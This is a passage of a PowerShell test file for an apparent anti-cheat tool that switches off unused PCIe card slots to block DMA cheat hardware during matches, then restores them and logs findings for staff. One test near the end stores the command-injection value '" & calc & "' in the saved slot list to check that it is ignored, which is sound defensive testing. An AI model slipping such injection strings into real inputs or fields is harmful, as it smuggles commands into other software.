        $global:P.S[$id] = $w; if (-not $on) { $global:P.OffAt[$id] = $global:P.Looks; if ($global:P.Unplug[$id]) { $global:P.Out[$global:P.Unplug[$id]] = 1 } }; return 'OK'
    }
    static [bool] Kept([string]$id) { return [bool]$global:P.Kept[$id] }
    static [bool] There($d) { if ($global:P.Out[$d[0]]) { return $false }; if (-not $d[1] -or $global:P.S[$d[1]] -ne 'off') { return $true }; return (($global:P.Looks - $global:P.OffAt[$d[1]]) -le $d[2]) }
    static [string[]] Present() { $global:P.Looks++; $o = @(); foreach ($d in $global:P.Devs) { if ([RecPci]::There($d)) { $o += [string]$d[0] } }; return $o }
    static [string[]] Nets() { $o = @(); foreach ($d in $global:P.Nets) { if ([RecPci]::There($d)) { $o += "$($d[0])|1|500" } }; return $o }
}
'@
function Use-Slots([string[]]$More = @()) {
    return [scriptblock]::Create($script:pciFake + "`n" + (@(foreach ($n in @('Set-CardSlot', 'Get-LinkedNets', 'Get-LostDevices', 'Wait-LostDevices', 'Test-SlotHarm', 'Get-SlotsOff', 'Disable-CardSlots', 'Restore-CardSlots') + $More) { @($top | Where-Object { $_.Name -eq $n })[0].Extent.Text }) -join "`n"))
}
# three slots that nothing uses, and a mouse and a network that have nothing to do with them. A row is: name, the slot it hangs on, how many looks later it drops.
function New-SlotPc {
    $global:P = @{ S = @{ A = 'on'; B = 'on'; C = 'on' }; Say = @{}; Log = (New-Object System.Collections.ArrayList); Looks = 0; OffAt = @{}; Unplug = @{}; Out = @{}; Kept = @{}; NoHelper = $false; Devs = @(@('USB\MOUSE', '', 0), @('PCI\CARD_B', 'B', 0)); Nets = @(, @('{N1}', '', 0)) }
    $global:SlotsTried = @(); $global:SlotsOff = @(); $global:SlotTimes = New-Object System.Collections.ArrayList; $global:SlotOwn = @{}; $global:SlotHelper = $null; $global:SlotHang = $false; $global:SlotLaptop = $false; $global:GuardCtl = $null; $global:AllowSystemChanges = $true; $global:Blocked = New-Object System.Collections.ArrayList
    return @(foreach ($n in 'A', 'B', 'C') { [PSCustomObject]@{ Port = $n; At = "0:1:$n"; Slot = "SLOT_$n"; Filled = ''; Outside = $false; Cards = @(); Use = 'empty'; Bridge = 0; CanOff = $true; Below = $(if ($n -eq 'B') { @('PCI\CARD_B') } else { @() }); State = 'on'; Off = $null; On = $null; Answer = '' } })
}
$script:slotStubs = {
    function Start-Sleep {}   # nothing in these tests needs real time
    function Start-SlotHelper { [void]$global:P.Log.Add('helper'); $global:SlotHelper = [PSCustomObject]@{ Ready = (-not $global:P.NoHelper); Next = $null } }; function Test-BluetoothDevice($id) { $id -eq 'USB\HEADSET' }; function Send-SlotHelper($l) { [void]$global:P.Log.Add("tell $l") }; function Stop-SlotHelper([switch]$Done) { [void]$global:P.Log.Add($(if ($Done) { 'end helper' } else { 'helper has to help' })) }
    function Save-Pending($n, $v, $t) { [void]$global:P.Log.Add("note $n " + (@($v) -join '+')) }; function Clear-Pending($n) { [void]$global:P.Log.Add("clear $n") }; function Update-CloseUndo { [void]$global:P.Log.Add('undo list ' + @($global:SlotsTried).Count) }
}
$script:noNets = @{ NetIds = @{} }
function Get-SlotStates { return (@('A', 'B', 'C' | ForEach-Object { $global:P.S[$_] }) -join ' ') }

T executed slots 'unused slots go off for the match and all come back at the end; what has to be undone is written down before the first switch' {
    $u = New-SlotPc; . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets; $off = Get-SlotStates; $n = @($global:SlotsOff).Count; $first = @($global:P.Log | Select-Object -First 5) -join ', '; $global:P.Log.Clear()
    $r = Restore-CardSlots; $end = $global:P.Log -join ', '
    if ($off -eq 'off off off' -and $n -eq 3 -and $first -eq 'note Slots A+B+C, undo list 3, helper, tell OFF A, off A' -and $r -and (Get-SlotStates) -eq 'on on on' -and $end -eq 'on A, on B, on C, end helper, clear Slots, undo list 0' -and $global:SlotsTried.Count -eq 0 -and ($global:TestCustody -join ' ') -match 'REVERTED :: 3 card slot' -and $u[0].Off -and $u[0].On -and $global:Collectors.Count -eq 0) { $true } else { "$off | $n | $first | $end" } }
T executed slots 'in read-only mode nothing is switched' { $u = New-SlotPc; $global:AllowSystemChanges = $false; . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets; (Get-SlotStates) -eq 'on on on' -and $global:P.Log.Count -eq 0 -and (Restore-CardSlots) }
T executed slots 'slots with a card in use, or that must stay on, are never sent to Windows' {
    $u = New-SlotPc; $u[0].Use = 'used'; $u[1].CanOff = $false; $u[2].Use = 'kept'; . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets; $global:P.Log.Count -eq 0 -and (Get-SlotStates) -eq 'on on on' }
T executed slots 'a slot that Windows refuses is switched on again to be sure, and the others still go off' {
    $u = New-SlotPc; $global:P.Say['off A'] = 'ERR|a program or driver is using it'; . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets; $s = Get-SlotStates; $l = $global:P.Log -join ', '
    $s -eq 'on off off' -and $l -match 'off A, on A, tell OFF B' -and $u[0].Answer -eq 'a program or driver is using it' -and ($global:TestCustody -join ' ') -match 'NOT switched off :: slot SLOT_A: a program' -and (Restore-CardSlots) -and (Get-SlotStates) -eq 'on on on' }
T executed slots 'when Windows refuses every slot nothing is left to undo' {
    $u = New-SlotPc; foreach ($n in 'A', 'B', 'C') { $global:P.Say["off $n"] = 'ERR|no administrator rights' }; . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets
    @($global:SlotsOff).Count -eq 0 -and @($global:SlotsTried).Count -eq 0 -and ($global:P.Log -join ', ') -match 'end helper, clear Slots, undo list 0$' }
T executed slots 'a slot for which Windows gives no answer stops the switching; when it goes off later after all, it is switched on at the end' {
    $u = New-SlotPc; $global:P.Say['off B'] = 'ERR|no answer from Windows within 15 seconds'; . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets; $a = Get-SlotStates; $c = $u[2].Answer
    $global:P.S.B = 'off'; $r = Restore-CardSlots; $a -eq 'off on on' -and $c -match '^not tried' -and $r -and (Get-SlotStates) -eq 'on on on' }
T executed slots 'the only slot gave no answer: it stays on the list, and is switched on at the end' {
    $u = @((New-SlotPc)[0]); $global:P.Say['off A'] = 'ERR|no answer from Windows within 15 seconds'; . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets; $open = @($global:SlotsTried).Count; $cl = ($global:P.Log -join ',') -match 'clear'
    $global:P.S.A = 'off'; $open -eq 1 -and -not $cl -and (Restore-CardSlots) -and $global:P.S.A -eq 'on' -and ($global:P.Log -join ',') -match 'clear Slots' }
T executed slots 'when the mouse goes away together with a slot, that slot is switched on again at once and the mouse is back' {
    $u = New-SlotPc; $global:P.Devs[0] = @('USB\MOUSE', 'B', 0); . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets
    (Get-SlotStates) -eq 'off on off' -and $u[1].Answer -match 'something else stopped working with it.*USB\\MOUSE' -and @($global:SlotsOff).Count -eq 2 -and [RecPci]::There($global:P.Devs[0]) }
T executed slots 'a device that the player unplugs at that moment does not keep the slot on, and it is looked for once more before the match' {
    $u = New-SlotPc; $global:P.Unplug.B = 'USB\MOUSE'; . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets; (Get-SlotStates) -eq 'off off off' -and -not $u[1].Answer -and $global:SlotBefore.Devices -contains 'USB\MOUSE' }
T executed slots 'without the helper program for emergencies nothing is switched, and staff can read why' {
    $u = New-SlotPc; $global:P.NoHelper = $true; . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets; $l = $global:P.Log -join ', '
    if ((Get-SlotStates) -eq 'on on on' -and $l -notmatch 'off [ABC]' -and $l -match 'clear Slots, undo list 0$' -and $u[0].Answer -match 'helper program' -and @($global:SlotsTried).Count -eq 0 -and @($global:SlotsOff).Count -eq 0) { $true } else { $l } }
T executed slots 'when Windows does not answer while the slots are switched on, no more slots are tried, the helper program goes on, and nobody waits twice' {
    $u = New-SlotPc; . (Use-Slots 'Step-CardSlotsBack'); . $script:slotStubs; Disable-CardSlots $u $script:noNets; foreach ($n in 'A', 'B', 'C') { $global:P.Say["on $n"] = 'ERR|no answer from Windows within 15 seconds' }; $global:P.Log.Clear(); $script:said = ''; function Write-Host($t) { $script:said += " $t" }
    Step-CardSlotsBack; $l = $global:P.Log -join ', '; $a = $script:said; $global:P.Log.Clear(); $script:said = ''; Step-CardSlotsBack; $again = $global:P.Log.Count; $global:SlotHang = $false
    if ($l -match '^on A, helper has to help' -and $l -notmatch 'on [BC]' -and $a -match 'choose RESTART once' -and $again -eq 0 -and -not $script:said -and $global:Collectors['Card slots switched on again'].State -eq 'Failed') { $true } else { "$l | $a | $again" } }
T executed slots 'the internet that drops a moment later brings every slot back' {
    $u = New-SlotPc; $global:P.Nets = @(, @('{N1}', 'C', 1)); . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u $script:noNets
    if ((Get-SlotStates) -eq 'on on on' -and @($global:SlotsOff).Count -eq 0 -and $u[0].Answer -match 'something else stopped working at the same time.*network connection \{N1\}' -and @($global:SlotsTried).Count -eq 0) { $true } else { (Get-SlotStates) + ' | ' + $u[0].Answer } }
T executed slots 'the network card in a slot that is switched off may go away with its slot' {
    $u = New-SlotPc; $global:P.Nets = @(@('{N1}', '', 0), @('{N2}', 'B', 0)); $u[1].Cards = @([PSCustomObject]@{ Name = 'LAN'; Dev = [PSCustomObject]@{ Id = 'PCI\CARD_B' } }); . (Use-Slots); . $script:slotStubs; Disable-CardSlots $u @{ NetIds = @{ 'PCI\CARD_B' = '{N2}' } }; (Get-SlotStates) -eq 'off off off' }
T executed slots 'a slot that does not come back is told to staff and to the player, stays on the list, and a later attempt clears it' {
    $u = New-SlotPc; . (Use-Slots 'Step-CardSlotsBack'); . $script:slotStubs; Disable-CardSlots $u $script:noNets; $global:P.Say['on B'] = 'ERR|Windows wants a restart first'; $global:P.Log.Clear(); $script:said = ''; function Write-Host($t) { $script:said += " $t" }
    Step-CardSlotsBack; $a = $script:said; $s = Get-SlotStates; $l = $global:P.Log -join ', '; $c = $global:Collectors['Card slots switched on again'].State; $left = @($global:SlotsTried).Count; $o1 = Outcome
    [void]$global:P.Say.Remove('on B'); $r = Restore-CardSlots
    if ($a -match 'choose RESTART once.*not "Shut down"' -and $s -eq 'on off on' -and $l -match 'helper has to help, undo list 1$' -and $l -notmatch 'clear' -and $c -eq 'Failed' -and $left -eq 1 -and $o1 -eq 'INCOMPLETE' -and $r -and (Get-SlotStates) -eq 'on on on' -and $global:Collectors['Card slots switched on again'].State -eq 'Completed') { $true } else { "$a | $s | $l | $c | $left | $o1 | $r" } }
T executed slots 'an error in the middle of the switching brings every slot back' {
    $u = New-SlotPc; . (Use-Slots 'Step-CardSlots', 'Get-SlotName'); . $script:slotStubs; function Read-CardFacts { @{ Laptop = $false } }; function Get-CardUnits { $u }; function Get-GoneCards {}; function Read-Events {}; $script:looks = 0
    function Get-LostDevices { $script:looks++; if ($script:looks -eq 2) { throw 'broken' } }; Step-CardSlots
    (Get-SlotStates) -eq 'on on on' -and ($global:TestNotes -join ' ') -match 'Switching off the unused card slots failed: broken' -and $global:SlotText -match 'no slot was switched off' -and @($global:SlotsTried).Count -eq 0 }
T executed slots 'the live watch hears that this script switches the slots on itself, and its last look is waited for' {
    $u = New-SlotPc; . (Use-Slots); . $script:slotStubs; $global:GuardCtl = @{ Slots = @(); SlotBusy = $false }; Disable-CardSlots $u $script:noNets; $a = @($global:GuardCtl.Slots).Count
    $global:GuardCtl.SlotBusy = $true; $script:naps = 0; function Start-Sleep { $script:naps++; if ($script:naps -eq 4) { [void]$global:P.Log.Add('look ended'); $global:GuardCtl.SlotBusy = $false } }; $global:P.Log.Clear()
    $r = Restore-CardSlots; $global:GuardCtl = $null; $a -eq 3 -and $r -and $global:P.Log[0] -eq 'look ended' -and $global:P.Log[1] -eq 'on A' }
# minutes later, right before the match: what is written on the screen, the slots, and what the live watch has to look after
$script:late = {
    $global:SlotUnits = New-SlotPc; . (Use-Slots); . $script:slotStubs; $global:GuardCtl = @{ Slots = @(); SlotBusy = $false }; $global:SlotLaptop = $false; $global:SlotUnits[1].Use = 'unused'
    $global:SlotUnits[1].Cards = @([PSCustomObject]@{ Name = 'Wi-Fi card'; Why = 'no network is connected to it'; Dev = [PSCustomObject]@{ Id = 'PCI\CARD_B'; Base = 2; Sub = 128 } })
    $global:P.Devs += , @('USB\HEADSET', 'B', 9); $global:P.Devs += , @('USB\STICK', '', 0); Disable-CardSlots $global:SlotUnits $script:noNets; $before = Get-SlotStates; $global:P.Looks += 50; $global:P.Log.Clear()
}
T executed slots 'right before the match: nothing else is missing, so nothing is touched' {
    $global:SlotUnits = New-SlotPc; . (Use-Slots); . $script:slotStubs; Disable-CardSlots $global:SlotUnits $script:noNets; $global:P.Log.Clear(); Test-SlotsBeforeMatch; $global:P.Log.Count -eq 0 -and (Get-SlotStates) -eq 'off off off' -and @($global:SlotsOff).Count -eq 3 }
T executed slots 'right before the match: a Bluetooth headset that died with the Wi-Fi card minutes later comes back, the slots stay on, and staff can read why' {
    . $script:late; Test-SlotsBeforeMatch; $s = Get-SlotStates; $w = @($global:GuardCtl.Slots).Count; $global:GuardCtl = $null; $f = @($global:Findings)
    if ($before -eq 'off off off' -and $s -eq 'on on on' -and $w -eq 0 -and @($global:SlotsOff).Count -eq 0 -and [RecPci]::There(@('USB\HEADSET', 'B', 9)) -and $f.Count -eq 1 -and $f[0].Title -eq $global:SlotTitles['shared'] -and (Get-FindingInfo $f[0]).Pri -eq 3 -and $f[0].Detail -match 'Wi-Fi card in slot SLOT_B: something else had stopped working by the start of the match.*USB\\HEADSET' -and $global:SlotText -match 'no slot was switched off') { $true } else { "$before | $s | $w | $($f.Count) | $($f[0].Detail) | $($global:SlotText)" } }
T executed slots 'right before the match: a USB stick that the player took out does not come back, so the slots go off again and are watched again' {
    . $script:late; $global:P.Devs[2] = @('USB\HEADSET', '', 0); $global:P.Out['USB\STICK'] = 1; Test-SlotsBeforeMatch; $s = Get-SlotStates; $w = @($global:GuardCtl.Slots).Count; $global:GuardCtl = $null
    if ($s -eq 'off off off' -and $w -eq 3 -and @($global:SlotsOff).Count -eq 3 -and $global:Findings.Count -eq 0 -and ($global:P.Log -join ' ') -match 'on A on B on C off A off B off C' -and (Restore-CardSlots) -and (Get-SlotStates) -eq 'on on on') { $true } else { "$s | $w | $($global:Findings.Count) | $($global:P.Log -join ' ')" } }
T executed slots 'a headset that died with the slot counts also when the player took a USB stick out at the same time' {
    . $script:late; $global:P.Out['USB\STICK'] = 1; Test-SlotsBeforeMatch; $global:GuardCtl = $null; (Get-SlotStates) -eq 'on on on' -and @($global:SlotsOff).Count -eq 0 }
T executed slots 'right before the match: slots that went on after a cancelled shutdown go off again, and are watched again' {
    $global:SlotUnits = New-SlotPc; . (Use-Slots); . $script:slotStubs; $global:GuardCtl = @{ Slots = @(); SlotBusy = $false }; Disable-CardSlots $global:SlotUnits $script:noNets; $global:P.S.A = 'on'; $global:P.S.C = 'on'; $global:GuardCtl.Slots = @(); $global:P.Log.Clear(); Test-SlotsBeforeMatch
    $w = @($global:GuardCtl.Slots).Count; $global:GuardCtl = $null; if ((Get-SlotStates) -eq 'off off off' -and $w -eq 3 -and ($global:P.Log -join ' ') -eq 'off A off C' -and $global:Findings.Count -eq 0 -and @($global:SlotsOff).Count -eq 3) { $true } else { "$(Get-SlotStates) | $w | $($global:P.Log -join ' ')" } }
T executed slots 'a shutdown that is stopped before the match is written down once, and the next answer of the helper is waited for, so that a second one is not held against the player' {
    $o = @(); foreach ($read in $false, $true) {
        $global:SlotUnits = New-SlotPc; . (Use-Slots); . $script:slotStubs; $global:Findings.Clear(); $global:FindingKeys.Clear(); $global:GuardCtl = @{ Slots = @(); SlotBusy = $false; SlotSays = $null }; Disable-CardSlots $global:SlotUnits $script:noNets
        $out = New-Object PSObject; $out | Add-Member ScriptMethod ReadLineAsync { 'the next answer' }; $next = [PSCustomObject]@{ IsCompleted = $true; Result = 'ENDING' }
        $global:SlotHelper = [PSCustomObject]@{ Ended = $null; Ready = $true; Id = 1; Next = $next; Proc = [PSCustomObject]@{ StandardOutput = $out } }; $global:GuardCtl.SlotSays = $(if ($read) { $null } else { $next }); $global:P.S.A = 'on'; Test-SlotsBeforeMatch
        $o += '{0} {1} {2} {3}' -f (Get-SlotStates), @($global:Findings | Where-Object { $_.Title -eq $global:SlotTitles['ending'] }).Count, $global:SlotHelper.Next, $global:GuardCtl.SlotSays
        # nothing was said, so nothing is waited for anew
        $global:SlotHelper.Next = [PSCustomObject]@{ IsCompleted = $false; Result = $null }; $global:P.S.A = 'on'; Test-SlotsBeforeMatch; $o += [string]$global:SlotHelper.Next.IsCompleted; $global:GuardCtl = $null; $global:SlotHelper = $null
    }
    $q = $o -join ' | '; if ($q -eq 'off off off 1 the next answer the next answer | False | off off off 0 the next answer the next answer | False') { $true } else { $q } }
T executed slots 'in read-only mode an unused card that stays on is not held against the player; a refusal by Windows is a lead' {
    $global:SlotUnits = New-SlotPc; $u = $global:SlotUnits[1]; $u.Use = 'unused'; $u.Cards = @([PSCustomObject]@{ Name = 'LAN'; Why = 'x'; Dev = [PSCustomObject]@{ Id = 'PCI\CARD_B'; Base = 2; Sub = 0 } }); $global:AllowSystemChanges = $false; Add-LeftCards; $n = $global:Findings.Count
    $global:AllowSystemChanges = $true; $u.Answer = 'a program or driver is using it'; Add-LeftCards; $n -eq 0 -and $global:Findings.Count -eq 1 -and $global:Findings[0].Title -eq $global:SlotTitles['left'] -and (Get-FindingInfo $global:Findings[0]).Pri -eq 2 }
T executed slots 'devices that come and go with a slot of this script are not the player''s doing; others, and later ones, are' {
    $n = Get-Date; $global:SlotOwn = @{ 'PCI\X' = $true }; $global:SlotTimes = New-Object System.Collections.ArrayList; [void]$global:SlotTimes.Add(@($n.AddMinutes(-10), $n.AddMinutes(-10).AddSeconds(3)))
    (Test-OwnSlotChange 'PCI\X' $n.AddMinutes(-10).AddSeconds(5)) -and -not (Test-OwnSlotChange 'PCI\X' $n.AddMinutes(-5)) -and -not (Test-OwnSlotChange 'USB\Y' $n.AddMinutes(-10)) -and -not (Test-OwnSlotChange 'PCI\X' $null) }

T executed cardstep 'the whole step: signs, an unused card, a slot that was off before and a card that is gone are written down, and the player keeps the card for the recording' {
    $global:FakeUnits = New-SlotPc; . (Use-Slots 'Step-CardSlots', 'Get-SlotName', 'Get-SlotRows'); . $script:slotStubs; $dev = { param($b, $s) [PSCustomObject]@{ Id = 'PCI\VEN_1&DEV_2\3'; Base = $b; Sub = $s; Started = $true; Gen = 2; Lanes = 1; MaxGen = 2; MaxLanes = 1; Serial = ''; Errors = 1; Service = 'x'; Problem = 0; First = $null; Arrived = $null } }
    $global:FakeUnits[0].Use = 'unused'; $global:FakeUnits[0].Cards = @([PSCustomObject]@{ Name = 'Capture Card'; Use = 'unused'; Why = 'no sound or video part is connected to it'; Soldered = $false; Dev = (& $dev 4 0); Signs = @() })
    $global:FakeUnits[1].Use = 'unused'; $global:FakeUnits[1].Cards = @([PSCustomObject]@{ Name = 'Ethernet'; Use = 'unused'; Why = 'no network is connected to it'; Soldered = $false; Dev = (& $dev 2 0); Signs = @([PSCustomObject]@{ Kind = 'chip'; Text = 'its number' }) })
    $global:FakeUnits[2].Use = 'off'; $global:FakeUnits[2].CanOff = $false; $global:FakeUnits[2].State = 'off before'; $global:FakeUnits[2].Answer = 'it was already switched off in Windows'
    function Read-CardFacts { @{ Laptop = $false; NetIds = @{} } }; function Get-CardUnits { $global:FakeUnits }; function Read-Events {}; function Get-GoneCards { [PSCustomObject]@{ Name = 'Old card'; Id = 'PCI\G'; Last = (Get-Date).AddDays(-2); First = (Get-Date).AddDays(-9) } }
    $global:Answers.Enqueue('keep'); Step-CardSlots; $t = @($global:Findings | ForEach-Object { '{0}/{1}' -f (Get-FindingInfo $_).Cat, (Get-Classification $_ (Get-FindingInfo $_)) }); $rows = @(Get-SlotRows); $x = $global:SlotText
    $ok = (Get-SlotStates) -eq 'on off on' -and $global:Answers.Count -eq 0 -and $global:Findings.Count -eq 5 -and @($t | Where-Object { $_ -eq 'Hardware (DMA)/Investigative lead' }).Count -ge 3 -and $x -match 'switched off from .*SLOT_B \(Ethernet\)' -and $x -match 'left on: slot SLOT_A \(the player said' -and $rows.Count -eq 3 -and $rows[1].SwitchedOff -and $rows[2].Card -match 'already switched off' -and $rows[0].NotSwitched -match 'the player said'
    if ($ok) { $true } else { "$(Get-SlotStates) | $($global:Findings.Count) | $($t -join ', ') | $x | $($rows.Count)" } }
T executed cardstep 'Wi-Fi that is gone for a few seconds is waited for; without any network the player is asked first, and the network card stays on' {
    $card = @{ Base = 2; Sub = 128; Net = @(2, 0) }; $a = Judge-Card (New-FakeCard 'M2_WIFI' $card); $b = Judge-Card (New-FakeCard 'M2_WIFI' $card @{} @{ Offline = $true }); $why = @(Get-CardUnits (New-FakeCard 'M2_WIFI' $card @{} @{ Offline = $true }))[0].Answer
    $script:naps = 0; $script:reads = 0; $script:net = @('', '', '{N1}'); function Start-Sleep { $script:naps++ }; function Get-LinkedNets { $n = $script:net[0]; if ($script:net.Count -gt 1) { $script:net = @($script:net | Select-Object -Skip 1) }; if ($n) { $n } }
    function Read-CardFacts { $script:reads++; @{ Laptop = $false; Offline = ($script:net[0] -eq '') } }; function Get-CardUnits {}; function Get-GoneCards {}; function Read-Events {}; function Disable-CardSlots {}; $ok0 = $global:PciOk; $global:PciOk = $true; $global:AllowSystemChanges = $true
    try { Step-CardSlots; $r1 = "$($script:naps),$($script:reads)"; $script:naps = 0; $script:reads = 0; $script:net = @(''); $global:Answers.Enqueue(''); Step-CardSlots; $r2 = "$($script:naps),$($script:reads)" } finally { $global:PciOk = $ok0 }
    if ($a -like 'unused,off*' -and $b -like 'unused,stays*' -and $why -match 'no network when the cards were checked' -and $r1 -eq '2,1' -and $r2 -eq '11,2' -and $global:Answers.Count -eq 0) { $true } else { "$a | $b | $why | $r1 | $r2" } }
T executed cardstep 'STOP at a question of this step ends the run and is not taken for a card that could not be read' {
    function Read-CardFacts { @{ Laptop = $false; Offline = $true } }; function Get-CardUnits {}; function Get-GoneCards {}; function Read-Events {}; function Disable-CardSlots { throw 'must not run' }; $global:AllowSystemChanges = $true; $global:SlotUnits = @()
    $global:Answers.Enqueue('stop'); $a = ''; try { Step-CardSlots } catch { $a = $_.Exception.Message }
    function Read-CardFacts { @{ Laptop = $false } }; function Get-CardUnits { [PSCustomObject]@{ Port = 'A'; Slot = 'S'; At = '0:1:1'; Outside = $false; Use = 'unused'; CanOff = $true; State = 'on'; Off = $null; Answer = ''; Cards = @([PSCustomObject]@{ Name = 'Capture Card'; Why = 'x'; Signs = @(); Dev = [PSCustomObject]@{ Id = 'PCI\V'; Base = 4; Sub = 0; Started = $true } }) } }
    $global:Answers.Enqueue('STOP'); $b = ''; try { Step-CardSlots } catch { $b = $_.Exception.Message }
    $a -eq $global:StoppedByPlayer -and $b -eq $global:StoppedByPlayer -and $global:Collectors.Count -eq 0 }
T executed cardstep 'cards that cannot be read are a missing check, never a pass, and nothing is switched' {
    $global:SlotsTried = @(); function Read-CardFacts { throw 'Windows listed no cards at all' }; function Disable-CardSlots { throw 'must not run' }; Step-CardSlots; (Outcome) -eq 'INCOMPLETE' -and $global:SlotText -match 'could not be checked' }
T executed cardstep 'a crash report with the number of a DMA violation is a background note; other crashes are not' {
    $global:SlotUnits = @(); function Read-CardFacts { @{ Laptop = $false } }; function Get-CardUnits {}; function Get-GoneCards {}; function Disable-CardSlots {}
    function Read-Events { foreach ($c in '0x000000e6 (0x0000000000000026, 0x1, 0x2, 0x3)', '0x000000d1 (0x0000000000000026, 0x1, 0x2, 0x3)') { [PSCustomObject]@{ TimeCreated = (Get-Date).AddDays(-1); Properties = @([PSCustomObject]@{ Value = $c }) } } }
    Step-CardSlots; $global:Findings.Count -eq 1 -and $global:Findings[0].Title -match 'DMA violation' -and (Get-FindingInfo $global:Findings[0]).Pri -eq 3 }
T executed cardwatch 'a slot that somebody switches on during the match is a strong concern' {
    function Get-ProcessAuditEvents {}; $global:SlotUnits = @([PSCustomObject]@{ Port = 'A'; Slot = 'PCIEX1_1'; At = '0:1:1' }); $global:MatchStart = (Get-Date).AddMinutes(-9); $global:MatchEnd = Get-Date; $global:SnapStart = @{ ProcList = @() }; $global:RuleChecked = @{}
    $global:GuardLog = @([PSCustomObject]@{ Kind = 'SLOT'; Time = (Get-Date).AddMinutes(-3); PID = 0; PPID = 0; Name = 'A'; Path = 'A'; Detail = 'this script switched it off again at once'; Sig = ''; Signer = ''; Sha256 = '' })
    Convert-GuardLog; $f = @($global:Findings | Where-Object { $_.Title -match 'card slot' }); $f.Count -eq 1 -and $f[0].Detail -match '^slot PCIEX1_1; this script switched it off again' -and (Get-FindingInfo $f[0]).Cat -eq 'DMA card' -and (Get-Classification $f[0] (Get-FindingInfo $f[0])) -eq 'Strong concern' }
T executed cardwatch 'the live watch switches a slot off again when somebody switches it on; when Windows shuts down it stops, and staff can read that' {
    . ([scriptblock]::Create($script:pciFake)); class RecClose { static [bool]$Closing = $false }; function Start-Sleep {}; $script:rec = @(); function Rec($kind, $name, $procId, $ppid, $path, $detail) { $script:rec += "$kind $path $detail" }
    $g = @($top | Where-Object { $_.Name -eq 'Start-SessionGuard' })[0]; $block = $g.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Extent.Text.StartsWith('if (@($ctl.Slots).Count -gt 0 -and') }, $true); if (-not $block) { return 'the part was not found' }
    $watch = [scriptblock]::Create($block.Extent.Text); $r = @()
    foreach ($says in $null, 'ENDING', '') {
        [void](New-SlotPc); $global:P.S.A = 'on'; $global:P.S.B = 'off'; $global:P.S.C = 'on'; $script:rec = @(); $lastSlot = [datetime]::MinValue; $now = Get-Date; $slotOn = @{}
        $ctl = @{ Slots = @('A', 'B', 'C'); SlotBusy = $false; SlotSays = $(if ($null -eq $says) { $null } else { [PSCustomObject]@{ IsCompleted = $true; Result = $says } }) }; . $watch; $r += '{0} / {1} / {2}' -f (Get-SlotStates), (@($script:rec | ForEach-Object { $_.Split(' ')[0] }) -join '+'), @($ctl.Slots).Count
    }
    $got = $r -join ' | '; if ($got -eq 'off off off / SLOT+SLOT / 3 | on off on / SLOTEND / 0 | off off off / SLOT+SLOT / 3') { $true } else { $got } }
T executed cardwatch 'a shutdown that was asked for during the check is a lead with its time' {
    function Get-ProcessAuditEvents {}; $global:SlotUnits = @(); $global:SlotText = 'x'; $global:MatchStart = (Get-Date).AddMinutes(-9); $global:MatchEnd = Get-Date; $global:SnapStart = @{ ProcList = @() }; $global:RuleChecked = @{}; $t = (Get-Date).AddMinutes(-3)
    $global:GuardLog = @([PSCustomObject]@{ Kind = 'SLOTEND'; Time = $t; PID = 0; PPID = 0; Name = ''; Path = ''; Detail = ''; Sig = ''; Signer = ''; Sha256 = '' })
    Convert-GuardLog; $f = @($global:Findings | Where-Object { $_.Title -match 'shut down' }); $f.Count -eq 1 -and $f[0].Detail -eq ('at ' + $t.ToString('HH:mm:ss')) -and (Get-FindingInfo $f[0]).Pri -eq 2 -and $global:SlotText -match 'asked to shut down at' }
if ($env:OS -eq 'Windows_NT') {
    T executed slotundo 'a slot that the player switched off for good after a crash of the check stays off' {
        $global:P = @{ S = @{ 'PCI\VEN_1022&DEV_1483\1' = 'off'; 'PCI\VEN_1022&DEV_1483\2' = 'off' }; Say = @{}; Log = (New-Object System.Collections.ArrayList); Looks = 0; OffAt = @{}; Unplug = @{}; Out = @{}; Kept = @{ 'PCI\VEN_1022&DEV_1483\2' = $true }; Devs = @(); Nets = @() }
        . ([scriptblock]::Create($script:pendingFns)); . (Use-Slots 'Restore-LeftoverChanges'); $global:PciOk = $true; $global:PendingKey = 'HKCU:\Software\RecRulesTest_' + [guid]::NewGuid().ToString('N'); $global:AllowSystemChanges = $true; $global:SlotsTried = @()
        try {
            Save-Pending 'Slots' ([string[]]@('PCI\VEN_1022&DEV_1483\1', 'PCI\VEN_1022&DEV_1483\2')) 'MultiString'; Microsoft.PowerShell.Management\New-ItemProperty -LiteralPath $global:PendingKey -Name Owner -Value '999999|1' -PropertyType String -Force | Out-Null
            Restore-LeftoverChanges; ($global:P.Log -join ',') -eq 'on PCI\VEN_1022&DEV_1483\1' -and -not (Test-Path -LiteralPath $global:PendingKey)
        } finally { if (Test-Path -LiteralPath $global:PendingKey) { Microsoft.PowerShell.Management\Remove-Item -LiteralPath $global:PendingKey -Recurse -Force } } }
    T executed slotundo 'slots that a crashed run left off are switched on at the next start; other names on the list are ignored' {
        $global:P = @{ S = @{ 'PCI\VEN_1022&DEV_1483\1' = 'off'; 'PCI\VEN_1022&DEV_1483\2' = 'on'; 'USB\VID_1' = 'off' }; Say = @{}; Log = (New-Object System.Collections.ArrayList); Looks = 0; OffAt = @{}; Unplug = @{}; Out = @{}; Kept = @{}; Devs = @(); Nets = @() }
        . ([scriptblock]::Create($script:pendingFns)); . (Use-Slots 'Restore-LeftoverChanges'); $global:PciOk = $true; $global:PendingKey = 'HKCU:\Software\RecRulesTest_' + [guid]::NewGuid().ToString('N'); $global:AllowSystemChanges = $true; $global:SlotsTried = @()
        try {
            $put = { Save-Pending 'Slots' ([string[]]@('PCI\VEN_1022&DEV_1483\1', 'PCI\VEN_1022&DEV_1483\2', 'USB\VID_1', '" & calc & "')) 'MultiString'; Microsoft.PowerShell.Management\New-ItemProperty -LiteralPath $global:PendingKey -Name Owner -Value '999999|1' -PropertyType String -Force | Out-Null }
            . $put; Restore-LeftoverChanges; $a = $global:P.Log -join ','; $gone = -not (Test-Path -LiteralPath $global:PendingKey)
